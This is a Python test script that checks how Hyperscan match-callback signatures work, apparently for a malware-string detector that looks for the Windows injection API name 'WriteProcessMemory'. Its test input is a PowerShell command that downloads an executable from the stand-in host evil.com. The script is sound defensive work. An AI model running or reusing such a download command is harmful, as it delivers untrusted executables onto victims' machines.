#!/usr/bin/env python3
"""Test Hyperscan callback signature."""

import hyperscan
import ctypes

# Test pattern
pattern = "WriteProcessMemory"
test_string = "Invoke-WebRequest -Uri 'http://evil.com/WriteProcessMemory.exe' -OutFile 'evil.exe'"

print("Testing different callback signatures:")
print()

# Hyperscan callback type
CALLBACK_TYPE = ctypes.CFUNCTYPE(
    ctypes.c_int,
    ctypes.c_uint,
    ctypes.c_ulonglong,
    ctypes.c_ulonglong,
    ctypes.c_uint,
    ctypes.POINTER(ctypes.c_size_t)
)

print("Test 1: Simple callback (return int)")
def on_match1(id, start, end, flags, context):
    print(f"  Match: id={id}, start={start}, end={end}")
    return 0  # Must return int

try:
    db = hyperscan.Database()
    db.compile(
        expressions=[pattern],
        ids=[0],
        elements=1,
        flags=[hyperscan.HS_FLAG_CASELESS | hyperscan.HS_FLAG_DOTALL]
    )
    scratch = hyperscan.Scratch(db)

    wrapped_callback = CALLBACK_TYPE(on_match1)
    db.scan(
        test_string.encode('utf-8'),
        scratch,
        wrapped_callback,
        None
    )
    print("  SUCCESS")
except Exception as e:
    print(f"  FAILED: {e}")

print()

print("Test 2: Callback without ctypes wrapper")
def on_match2(id, start, end, flags, context):
    print(f"  Match: id={id}, start={start}, end={end}")

try:
    db = hyperscan.Database()
    db.compile(
        expressions=[pattern],
        ids=[0],
        elements=1,
        flags=[hyperscan.HS_FLAG_CASELESS | hyperscan.HS_FLAG_DOTALL]
    )
    scratch = hyperscan.Scratch(db)

    db.scan(
        test_string.encode('utf-8'),
        scratch,
        on_match2,
        None
    )
    print("  SUCCESS")
except Exception as e:
    print(f"  FAILED: {e}")

print()

print("Test 3: Check hyperscan.scan signature")
import inspect
sig = inspect.signature(hyperscan.Database.scan)
print(f"  scan signature: {sig}")
